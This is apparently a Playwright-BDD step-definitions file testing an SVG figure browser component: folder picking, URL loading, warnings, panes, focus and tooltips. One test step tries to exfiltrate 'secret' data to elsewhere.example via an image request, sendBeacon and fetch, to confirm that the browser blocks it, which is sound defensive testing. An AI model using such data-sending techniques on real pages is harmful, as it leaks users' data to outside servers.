const fs = require('node:fs');
const path = require('node:path');
const { pathToFileURL } = require('node:url');
const { expect } = require('@playwright/test');
const { createBdd } = require('playwright-bdd');

const { Given, When, Then } = createBdd();

// Playwright's CSS locators reach into the component's open shadow root.
// A group's own label is its first direct <text> child.
const label = (page, id) => page.locator(`#fig [id="${id}"] > text`).first();

async function expectFigure(page, name) {
  await expect(page.locator('#files button[aria-current="true"]')).toHaveText(name);
  await expect(page.locator('#fig svg')).toBeVisible();
}

Given('I open the figure {string}', async ({ page }, name) => {
  await page.goto(`browse.html#${name}`);
  await expectFigure(page, name);
});

Given('I open the site at {string}', async ({ page }, address) => {
  await page.goto(`../public/${address}`);
});

const internetRequests = new WeakMap();

// Serves the template next to the test figures, the way a user would place it.
async function openTemplate(page, hash = '') {
  const requests = [];
  internetRequests.set(page, requests);
  await page.route((url) => url.hostname !== '127.0.0.1', (route) => {
    const url = route.request().url();
    requests.push(url);
    return url.endsWith('/svg-browser.js')
      ? route.fulfill({ path: path.join(__dirname, '../public/svg-browser.js') })
      : route.abort();
  });
  await page.route('**/test/figures.html', (route) =>
    route.fulfill({ path: path.join(__dirname, '../template/figures.html') }));
  await page.goto(`figures.html${hash}`);
}

// As with File > Open in the browser: a file:// page, no web server.
Given('I open the local HTML file {string}', async ({ page }, template) => {
  const requests = [];
  internetRequests.set(page, requests);
  await page.route(/^https?:/, (route) => {
    const url = route.request().url();
    requests.push(url);
    return url.endsWith('/svg-browser.js')
      ? route.fulfill({ path: path.join(__dirname, '../public/svg-browser.js') })
      : route.abort();
  });
  await page.goto(pathToFileURL(path.join(__dirname, '../template', template)).href);
});

// The browser's own folder dialog can't be automated, so it is replaced by one that returns
// a real folder handle, from the browser's private storage, with copies of the files.
// Not possible on file:// pages, which have no such storage.
When('I pick the folder {string}', async ({ page }, folder) => {
  const dir = path.join(__dirname, '..', folder);
  const files = fs.readdirSync(dir).filter((f) => /\.(svg|md)$/.test(f))
    .map((f) => [f, fs.readFileSync(path.join(dir, f), 'utf8')]);
  await page.evaluate(({ folder, files }) => {
    window.showDirectoryPicker = async () => {
      const root = await navigator.storage.getDirectory();
      const handle = await root.getDirectoryHandle(folder, { create: true });
      for (const [name, text] of files) {
        const out = await (await handle.getFileHandle(name, { create: true })).createWritable();
        await out.write(text);
        await out.close();
      }
      return handle;
    };
  }, { folder, files });
  await page.locator('#pick').click();
});

// Firefox and Safari have no showDirectoryPicker; there the component uses a file input.
When('I pick the folder {string} in a browser without folder access', async ({ page }, folder) => {
  await page.evaluate(() => { window.showDirectoryPicker = undefined; });
  const chooser = page.waitForEvent('filechooser');
  await page.locator('#pick').click();
  await (await chooser).setFiles(path.join(__dirname, '..', folder));
});

// A page on another server that allows other sites to read it. The files it links to
// are answered from test/ by name, whatever folder the link points to.
Given('the page {string} links to {string}', async ({ page }, address, links) => {
  const headers = { 'access-control-allow-origin': '*' };
  await page.route(`${new URL(address).origin}/**`, (route) => {
    const url = route.request().url();
    if (url === address) {
      const body = links.split(', ').map((l) => `<p>See <a href="${l}">a link</a></p>`).join('');
      return route.fulfill({ headers, contentType: 'text/html', body });
    }
    const file = path.join(__dirname, path.basename(new URL(url).pathname));
    return url.includes('/figures/') && fs.existsSync(file)
      ? route.fulfill({ headers, path: file })
      : route.fulfill({ headers, status: 404 });
  });
});

Then('the list of figures is {string}', async ({ page }, names) => {
  await expect(page.locator('#files button')).toHaveText(names.split(', '));
});

When('I open the URL {string}', async ({ page }, url) => {
  await page.locator('#site').click();
  await page.locator('#url').fill(url);
  await page.locator('#urlform button').click();
});

Then('there is a warning about {string}', async ({ page }, text) => {
  await expect(page.locator('#warnings')).toContainText(text);
});

Given('I open the local template with the figure {string}', async ({ page }, name) => {
  await openTemplate(page, `#${name}`);
  await expectFigure(page, name);
});

// Answers the real address from public/, so the code that is about to be deployed runs
// under the github.io host name. Like GitHub Pages, it gives 404 instead of folder
// listings. Other hosts are blocked.
Given('I open the demo on GitHub Pages', async ({ page }) => {
  const site = 'https://madsh.github.io/svg-browser/';
  await page.route('**/*', (route) => {
    const url = route.request().url().split(/[?#]/)[0];
    if (!url.startsWith(site)) return route.abort();
    const file = path.join(__dirname, '../public', url.slice(site.length) || 'index.html');
    return fs.existsSync(file) && fs.statSync(file).isFile()
      ? route.fulfill({ path: file })
      : route.fulfill({ status: 404, body: 'Not found' });
  });
  await page.goto(site);
});

When('I choose the figure {string}', async ({ page }, name) => {
  await page.locator(`#files button[data-n="${name}"]`).click();
});

Then('the figure {string} is shown', async ({ page }, name) => {
  await expectFigure(page, name);
});

Then('the only internet request is {string}', async ({ page }, url) => {
  await page.waitForLoadState('networkidle');
  expect(internetRequests.get(page)).toEqual([url]);
});

When('I click on {string}', async ({ page }, id) => {
  await label(page, id).click();
});

When('I click outside the elements', async ({ page }) => {
  await page.locator('#fig svg').click({ position: { x: 2, y: 2 } });
});

When('I choose the language {string}', async ({ page }, code) => {
  await page.locator('#langbtn').click();
  await page.locator(`#langmenu button[data-l="${code}"]`).click();
});

Then('the title is {string}', async ({ page }, title) => {
  await expect(page.locator('#title')).toHaveText(title);
});

Then('{string} has the label {string}', async ({ page }, id, text) => {
  // A label can be several lines, each a text of its own.
  await expect.poll(async () => (await page.locator(`#fig [id="${id}"] > text`).allTextContents())
    .map((line) => line.trim()).join(' ')).toBe(text);
});

Then('the description heading is {string}', async ({ page }, text) => {
  await expect(page.locator('#desc h2')).toHaveText(text);
});

Then('the description says {string}', async ({ page }, text) => {
  await expect(page.locator('#desc p')).toHaveText(text);
});

Then('the description is formatted as {string}', async ({ page }, html) => {
  await expect.poll(() => page.locator('#desc p').innerHTML()).toBe(html);
});

Then('the link {string} goes to {string}', async ({ page }, text, url) => {
  await expect(page.locator('#desc a').getByText(text, { exact: true })).toHaveAttribute('href', url);
});

Then('the description has the parts', async ({ page }, table) => {
  await expect.poll(() => page.locator('#desc > :not(h2)').evaluateAll((parts) => parts.map((part) => {
    const items = [...part.querySelectorAll('li')].map((item) => item.textContent);
    return [part.localName + (part.start ? ` from ${part.start}` : ''), items.join(', ') || part.textContent];
  }))).toEqual(table.raw());
});

Then('the narrative says {string}', async ({ page }, text) => {
  await expect(page.locator('#desc h2')).toHaveCount(0);
  await expect(page.locator('#desc p')).toHaveText(text);
});

Then('there are no warnings', async ({ page }) => {
  await expect(page.locator('#title')).not.toBeEmpty(); // set once loading has finished
  await expect(page.locator('#warnings')).toBeHidden();
});

Then('I can only load a folder', async ({ page }) => {
  await expect(page.locator('#pick')).toBeVisible();
  await expect(page.locator('#site')).toBeHidden();
  await expect(page.locator('#url')).toBeHidden();
});

// Tries to send data the ways a script could without leaving the page.
Then('the browser blocks sending data to other servers', async ({ page }) => {
  const before = internetRequests.get(page).length;
  const fetched = await page.evaluate(async () => {
    const address = 'https://elsewhere.example/?data=secret';
    new Image().src = address;
    navigator.sendBeacon(address, 'secret');
    return fetch(address, { method: 'POST', mode: 'no-cors', body: 'secret' }).then(() => true, () => false);
  });
  await page.waitForTimeout(300);
  expect(fetched).toBe(false);
  expect(internetRequests.get(page).slice(before)).toEqual([]);
});

Then('the source is {string}', async ({ page }, name) => {
  await expect(page.locator('#where')).toHaveAttribute('title', name); // seen with the mouse over it
  await expect(page.locator('#where')).toHaveText(name.replace(/^\w+:\/\//, ''));
});

Then('the source takes one line, with all of {string} visible', async ({ page }, site) => {
  await expect(page.locator('#where b')).toHaveText(site);
  const [whole, first, rest] = await page.locator('#where, #where b, #where span').evaluateAll((all) =>
    all.map((e) => ({ height: e.offsetHeight, line: parseFloat(getComputedStyle(e).lineHeight), cut: e.scrollWidth > e.clientWidth })));
  expect(whole.height).toBeLessThan(1.5 * whole.line);
  expect(first.cut).toBe(false);
  expect(rest.cut).toBe(true);
});

When('I toggle the menu', async ({ page }) => {
  await page.locator('#toggle').click();
});

Then('the menu is open', async ({ page }) => {
  for (const id of ['#toggle', '#files', '#source']) await expect(page.locator(id)).toBeVisible();
});

Then('only the menu button is left of the menu', async ({ page }) => {
  await expect(page.locator('#toggle')).toBeVisible();
  for (const id of ['#files', '#warnings', '#source']) await expect(page.locator(id)).toBeHidden();
  await expect.poll(() => page.locator('#aside').evaluate((e) => e.offsetWidth)).toBe(0);
});

Then('the language button is in the top right corner', async ({ page }) => {
  const box = await page.locator('#langbtn').boundingBox();
  const right = await page.evaluate(() => document.documentElement.clientWidth);
  expect(right - (box.x + box.width)).toBe(20);
  expect(box.y).toBe(12);
});

When('I press {string}', async ({ page }, key) => {
  await page.keyboard.press(key);
});

When('I press {string} {int} times', async ({ page }, key, times) => {
  for (let i = 0; i < times; i++) await page.keyboard.press(key);
});

When('I type in the address field and press {string}', async ({ page }, key) => {
  await page.locator('#site').click();
  await page.locator('#url').press(key);
});

When('I click on the text {string}', async ({ page }, text) => {
  await page.locator('#desc').getByText(text).click({ position: { x: 4, y: 8 } });
});

Then('the narrative has {int} steps', async ({ page }, count) => {
  await expect(page.locator('#desc h2')).toHaveCount(0);
  await expect(page.locator('#desc.steps :is(p, li)')).toHaveCount(count);
});

Then('the current step is {string}', async ({ page }, text) => {
  await expect(page.locator('#desc [aria-current="step"]')).toHaveText(text);
});

Then('no step is current', async ({ page }) => {
  await expect(page.locator('#desc')).toBeVisible();
  await expect(page.locator('#desc [aria-current="step"]')).toHaveCount(0);
});

// Comma-separated ids, in alphabetical order.
Then('{string} is highlighted', async ({ page }, ids) => {
  await expect.poll(() => page.locator('#fig').evaluate((fig) =>
    [...fig.querySelectorAll('.light [data-for]')].map((n) => n.dataset.for).sort().join(', '))).toBe(ids);
});

const looks = new WeakMap();
const look = (page) => page.locator('#fig').evaluate((fig) =>
  [...fig.querySelectorAll('svg > g[id], svg > g[id] *')].map((n) => {
    const { fill, stroke, strokeWidth, fontSize, fontWeight, opacity } = getComputedStyle(n);
    const { x, y, width, height } = n.getBoundingClientRect();
    return { fill, stroke, strokeWidth, fontSize, fontWeight, opacity, x, y, width, height };
  }));

When('I notice how the elements look', async ({ page }) => {
  looks.set(page, await look(page));
});

Then('the elements look the same as before', async ({ page }) => {
  expect(looks.get(page).length).toBeGreaterThan(0);
  expect(await look(page)).toEqual(looks.get(page));
});

Then('nothing is highlighted', async ({ page }) => {
  await expect(page.locator('#fig svg')).toBeVisible();
  await expect(page.locator('#fig .light')).toHaveCount(0);
});

const focused = (page) => page.locator('svg-browser').evaluate((e) => {
  const a = e.shadowRoot.activeElement;
  return a && (a.id || a.textContent);
});

// The heading in the text pane shows which element has the focus; the figure is not shaded.
Then('the focus is on {string}', async ({ page }, id) => {
  await expect.poll(() => focused(page)).toBe(id);
  await expect(page.locator('#desc h2')).toHaveText(await label(page, id).textContent());
  await expect(page.locator('#fig .light')).toHaveCount(0);
});

Then('the focus is on the whole view', async ({ page }) => {
  await expect.poll(() => focused(page)).toBe(null);
  await expect(page.locator('#fig .light')).toHaveCount(0);
  await expect(page.locator('#desc h2')).toHaveCount(0);
  await expect(page.locator('#desc.steps :is(p, li)').first()).toBeVisible();
  await expect(page.locator('#desc [aria-current="step"]')).toHaveCount(0);
});

Then('the menu button has the focus', async ({ page }) => {
  await expect.poll(() => focused(page)).toBe('toggle');
});

Then('the button {string} has the focus', async ({ page }, text) => {
  await expect.poll(() => focused(page)).toBe(text);
});

Then('the language menu lists {string}', async ({ page }, names) => {
  await expect(page.locator('#langmenu button span:first-child')).toHaveText(names.split(', '));
});

Then('the warnings are', async ({ page }, table) => {
  await expect(page.locator('#warnings > *')).toHaveCount(1); // the list, without a heading
  await expect(page.locator('#warnings li')).toHaveText(table.raw().map(([text]) => text));
});

Given('the window is {int} pixels high', async ({ page }, height) => {
  await page.setViewportSize({ width: 1000, height });
});

Then('the warnings are in the left menu, between the figures and the source', async ({ page }) => {
  for (const id of ['#warnings', '#source']) await expect(page.locator(id)).toBeInViewport({ ratio: 1 });
  const [files, warnings, source] = await Promise.all(
    ['#files', '#warnings', '#source'].map((id) => page.locator(id).boundingBox()));
  expect(warnings.y).toBeGreaterThanOrEqual(files.y + files.height);
  expect(source.y).toBeGreaterThanOrEqual(warnings.y + warnings.height);
  expect(warnings.x + warnings.width).toBeLessThanOrEqual(await paneWidth(page, 'menu'));
});

Then('there is the warning {string}', async ({ page }, text) => {
  await expect(page.locator('#warnings li').getByText(text, { exact: true })).toBeVisible();
});

Then('the only warning is', async ({ page }, text) => {
  await expect(page.locator('#warnings li')).toHaveCount(1);
  expect((await page.locator('#warnings li').innerText()).trim()).toBe(text);
});

Then('there are {int} warnings', async ({ page }, count) => {
  await expect(page.locator('#warnings li')).toHaveCount(count);
});

// What the server answers for a file in test/, instead of what is on disk.
const replaced = new WeakMap();
async function replaceFile(page, file, text) {
  replaced.set(page, { ...replaced.get(page), [file]: text });
  await page.route(`**/test/${file}`, (route) => route.fulfill({ body: text }));
}

Given('the file {string} says', async ({ page }, file, text) => {
  await replaceFile(page, file, text);
});

// As if the file was edited and saved while the figure is open.
When('I edit {string} from {string} to {string}', async ({ page }, file, from, to) => {
  const text = replaced.get(page)?.[file] ?? fs.readFileSync(path.join(__dirname, file), 'utf8');
  expect(text).toContain(from);
  await replaceFile(page, file, text.replaceAll(from, to));
});

When('I delete {string}', async ({ page }, file) => {
  await page.route(`**/test/${file}`, (route) => route.fulfill({ status: 404 }));
});

When('the server stops', async ({ page }) => {
  await page.route('**/*', (route) => route.abort());
});

When('I toggle the text', async ({ page }) => {
  await page.locator('#texttoggle').click();
});

Then('the text is to the right of the figure', async ({ page }) => {
  const [figure, text] = [await page.locator('#fig').boundingBox(), await page.locator('#desc').boundingBox()];
  expect(text.x).toBeGreaterThanOrEqual(figure.x + figure.width);
});

Then('only the text button is left of the text', async ({ page }) => {
  await expect(page.locator('#texttoggle')).toBeVisible();
  await expect(page.locator('#desc')).toBeHidden();
  await expect.poll(() => page.locator('#text').evaluate((e) => e.offsetWidth)).toBe(0);
});

const figureWidths = new WeakMap();
When('I notice how wide the figure is', async ({ page }) => {
  figureWidths.set(page, (await page.locator('#fig').boundingBox()).width);
});

Then('the figure is wider than before', async ({ page }) => {
  await expect.poll(async () => (await page.locator('#fig').boundingBox()).width).toBeGreaterThan(figureWidths.get(page) + 300);
});

const pane = { menu: '#aside', text: '#text', warning: '#warnings' };
const paneHeight = (page, name) => page.locator(pane[name]).evaluate((e) => e.offsetHeight);
const paneWidth = (page, name) => page.locator(pane[name]).evaluate((e) => e.offsetWidth);

When(/^I drag the edge of the (\w+) pane (\d+) pixels (?:to the )?(left|right|up|down)$/, async ({ page }, name, distance, direction) => {
  const box = await page.locator(`#${name}grip`).boundingBox();
  const [x, y] = [box.x + box.width / 2, box.y + Math.min(box.height / 2, 200)];
  const [dx, dy] = { left: [-1, 0], right: [1, 0], up: [0, -1], down: [0, 1] }[direction];
  await page.mouse.move(x, y);
  await page.mouse.down();
  await page.mouse.move(x + dx * distance, y + dy * distance, { steps: 5 });
  await page.mouse.up();
});

Then('the {word} pane is {int} pixels wide', async ({ page }, name, width) => {
  await expect.poll(() => paneWidth(page, name)).toBe(width);
});

Then('the {word} pane is {int} pixels high', async ({ page }, name, height) => {
  await expect.poll(() => paneHeight(page, name)).toBe(height);
});

// For a figure whose only warning is that it has no markdown.
Then('the warning pane is no higher than its text', async ({ page }) => {
  await expect(page.locator('#warnings li')).toHaveText([/^No markdown file/]); // waits for the new figure
  const [pane, text] = [await paneHeight(page, 'warning'), await page.locator('#warnings ul').evaluate((e) => e.offsetHeight)];
  expect(pane).toBeGreaterThan(text);
  expect(pane - text).toBeLessThan(15);
});

Then('the list of figures is at least {int} pixels high', async ({ page }, height) => {
  expect(await page.locator('#files').evaluate((e) => e.offsetHeight)).toBeGreaterThanOrEqual(height);
});

Then('the edge of the warning pane is hidden', async ({ page }) => {
  await expect(page.locator('#warninggrip')).toBeHidden();
});

When('I move the keyboard focus to the edge of the {word} pane', async ({ page }, name) => {
  await page.locator(`#${name}grip`).focus();
});

const answers = new WeakMap();
Given('the page {string} answers with an error after the menu is closed', async ({ page }, address) => {
  await page.route(address, async (route) => {
    await new Promise((resolve) => answers.set(page, resolve));
    await route.fulfill({ status: 500, headers: { 'access-control-allow-origin': '*' } });
  });
});

When('the page answers', async ({ page }) => {
  await expect.poll(() => answers.has(page)).toBe(true);
  answers.get(page)();
});

Then('the title is below the buttons at the top', async ({ page }) => {
  const title = await page.locator('#title').boundingBox();
  for (const id of ['#toggle', '#texttoggle', '#langbtn']) {
    const button = await page.locator(id).boundingBox();
    expect(title.y).toBeGreaterThanOrEqual(button.y + button.height);
  }
});

Then('the text scrolls up and down only', async ({ page }) => {
  await expect(page.locator('#desc')).toContainText('a_long_address');
  const size = await page.locator('#desc').evaluate((e) => [e.scrollHeight > e.clientHeight, e.scrollWidth > e.clientWidth]);
  expect(size).toEqual([true, false]);
});

Then('the text reaches the bottom of the window', async ({ page }) => {
  const box = await page.locator('#desc').boundingBox();
  expect(box.y + box.height).toBe(page.viewportSize().height);
});

Then('the text pane shows only the narrative', async ({ page }) => {
  await expect(page.locator('#desc > *')).toHaveCount(1); // the list itself
});

When('I move the mouse over {string}', async ({ page }, id) => {
  await label(page, id).hover();
});

When('I move the mouse away from the elements', async ({ page }) => {
  const box = await page.locator('#fig').boundingBox();
  await page.mouse.move(box.x + 2, box.y + 2);
});

Then('the description at the mouse is {string} with the heading {string}', async ({ page }, text, heading) => {
  await expect(page.locator('#tip h2')).toHaveText(heading);
  await expect(page.locator('#tip p')).toHaveText(text);
  await expect(page.locator('#tip')).toBeInViewport({ ratio: 1 });
});

// The mouse is on the label, so its centre is where the mouse is.
Then('it is next to the mouse on {string}', async ({ page }, id) => {
  const [l, tip] = [await label(page, id).boundingBox(), await page.locator('#tip').boundingBox()];
  const [x, y] = [l.x + l.width / 2, l.y + l.height / 2];
  const gap = (p, start, size) => Math.max(start - p, p - start - size, 0);
  expect(gap(x, tip.x, tip.width)).toBeLessThan(20);
  expect(gap(y, tip.y, tip.height)).toBeLessThan(25);
  expect(gap(x, tip.x, tip.width) + gap(y, tip.y, tip.height)).toBeGreaterThan(0); // not under it
});

Then('there is no description at the mouse', async ({ page }) => {
  await expect(page.locator('#tip')).toBeHidden();
});

Then('the current figure is visible in the list', async ({ page }) => {
  const [list, current] = [await page.locator('#files').boundingBox(),
    await page.locator('#files button[aria-current="true"]').boundingBox()];
  expect(current.y).toBeGreaterThanOrEqual(list.y - 1);
  expect(current.y + current.height).toBeLessThanOrEqual(list.y + list.height + 1);
});

const tabs = new WeakMap();
When('I click on {string} in the warning {string}', async ({ page }, name, text) => {
  const tab = page.waitForEvent('popup');
  await page.locator('#warnings li').filter({ hasText: text }).getByRole('link', { name, exact: true }).click();
  tabs.set(page, await tab);
});

Then('a new tab shows the file {string}', async ({ page }, file) => {
  const tab = tabs.get(page);
  await tab.waitForLoadState();
  const text = fs.readFileSync(path.join(__dirname, file), 'utf8').trim();
  expect((await tab.locator('body').innerText()).trim()).toBe(text);
});

// Scripts can't see what the browser highlights, only what the address asks for and the scrolling.
Then('it is scrolled to {string} and highlights it', async ({ page }, text) => {
  const tab = tabs.get(page);
  expect(decodeURIComponent(new URL(tab.url()).hash)).toBe(`#:~:text=${text}`);
  await expect.poll(() => tab.evaluate((wanted) => {
    const node = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT).nextNode();
    const range = document.createRange();
    range.setStart(node, node.data.indexOf(wanted));
    range.setEnd(node, node.data.indexOf(wanted) + wanted.length);
    const { top, bottom } = range.getBoundingClientRect();
    return top >= 0 && bottom <= innerHeight;
  }, text)).toBe(true);
});

Then('it is not scrolled', async ({ page }) => {
  expect(new URL(tabs.get(page).url()).hash).toBe('');
  expect(await tabs.get(page).evaluate(() => scrollY)).toBe(0);
});

Then('the link was to {string} after {string} and before {string}', async ({ page }, text, before, after) => {
  expect(decodeURIComponent(new URL(tabs.get(page).url()).hash)).toBe(`#:~:text=${before}-,${text},-${after}`);
});

Then('the links in the warnings are {string}', async ({ page }, names) => {
  await expect(page.locator('#warnings a')).toHaveText(names.split(', '));
});

Then('the warning {string} is not a link', async ({ page }, text) => {
  await expect(page.locator('#warnings li').getByText(text, { exact: true })).toBeVisible();
  await expect(page.locator('#warnings a')).toHaveCount(0);
});

// What the server lists for the folder test/, by figure name.
Given('the folder contains {string}', async ({ page }, names) => {
  const body = names.split(', ').map((n) => `<a href="${n}.svg">${n}.svg</a>`).join('');
  await page.route(/\/test\/$/, (route) => route.fulfill({ contentType: 'text/html', body }));
});

When('I save a new figure {string} in the picked folder {string}', async ({ page }, name, folder) => {
  const svg = fs.readFileSync(path.join(__dirname, '2-validation-no-markdown.svg'), 'utf8');
  await page.evaluate(async ({ name, folder, svg }) => {
    const dir = await (await navigator.storage.getDirectory()).getDirectoryHandle(folder);
    const out = await (await dir.getFileHandle(`${name}.svg`, { create: true })).createWritable();
    await out.write(svg);
    await out.close();
  }, { name, folder, svg });
});

Then('the list of figures includes {string}', async ({ page }, name) => {
  await expect(page.locator(`#files button[data-n="${name}"]`)).toBeVisible();
});

Then('the list of figures does not include {string}', async ({ page }, name) => {
  await expect(page.locator('#files button').first()).toBeVisible();
  await expect(page.locator(`#files button[data-n="${name}"]`)).toHaveCount(0);
});

Then('the figure has {int} elements', async ({ page }, count) => {
  await expect(page.locator('#fig [tabindex]')).toHaveCount(count);
});

Then('the relation is {string}', async ({ page }, text) => {
  await expect(page.locator('#desc .ends')).toHaveText(text);
});

// Compares with the file itself, without the viewer touching it. The one difference allowed is
// that names are not cut off: Archi clips them to their width in its own font, so on a computer
// without that font, like the one running the tests on GitHub, the file loses the last letters.
Then('the figure looks exactly like the file {string}', async ({ page }, file) => {
  await page.locator('#fig svg').hover({ position: { x: 1, y: 1 } });
  const shown = await page.locator('#fig svg').screenshot();
  const svg = fs.readFileSync(path.join(__dirname, file), 'utf8').replace(/^[^]*?(?=<svg)/, '');
  await page.locator('#fig').evaluate((fig, text) => {
    const old = fig.querySelector('svg');
    const original = document.importNode(new DOMParser().parseFromString(text, 'image/svg+xml').documentElement, true);
    for (const name of original.querySelectorAll('text')) name.closest('[clip-path]')?.removeAttribute('clip-path');
    old.replaceWith(original);
  }, svg);
  expect((await page.locator('#fig svg').screenshot()).equals(shown)).toBe(true);
});

Then('the labels of {string} stay clear of the icon', async ({ page }, id) => {
  const [icon, texts] = await page.locator(`#fig [id="${id}"]`).evaluate((g) => [
    g.querySelector('circle').getBoundingClientRect().left,
    [...g.querySelectorAll('text')].map((t) => t.getBoundingClientRect().right)]);
  const top = Math.max(...texts);
  expect(top).toBeLessThan(icon + 1);
});

Given('the names in {string} are drawn as shapes', async ({ page }, file) => {
  const svg = fs.readFileSync(path.join(__dirname, file), 'utf8').replace(/<text[^]*?<\/text\s*>/g, '');
  expect(svg).not.toContain('<text');
  await page.route(`**/test/${file}`, (route) => route.fulfill({ contentType: 'image/svg+xml', body: svg }));
});

Then('the sources are', async ({ page }, table) => {
  await expect(page.locator('#desc .sources div')).toHaveText(table.raw().map(([key, source]) => `${key}: ${source}`));
});

Then('the tooltip on {string} is {string}', async ({ page }, label, text) => {
  await expect(page.locator('#desc .cite abbr').getByText(label, { exact: true }).first()).toHaveAttribute('title', text);
});

Then('no sources are listed', async ({ page }) => {
  await expect(page.locator('#desc .sources')).toHaveCount(0);
});

Then('the citation {string} links to {string}', async ({ page }, number, url) => {
  await expect(page.locator('#desc .cite a').getByText(number, { exact: true })).toHaveAttribute('href', url);
});

Given('the computer uses dark mode', async ({ page }) => {
  await page.emulateMedia({ colorScheme: 'dark' });
});

Then('the figure has a {string} background', async ({ page }, color) => {
  await expect(page.locator('#fig > svg')).toHaveCSS('background-color', { white: 'rgb(255, 255, 255)', transparent: 'rgba(0, 0, 0, 0)' }[color]);
});

Given('the window is as small as a phone', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 780 });
});
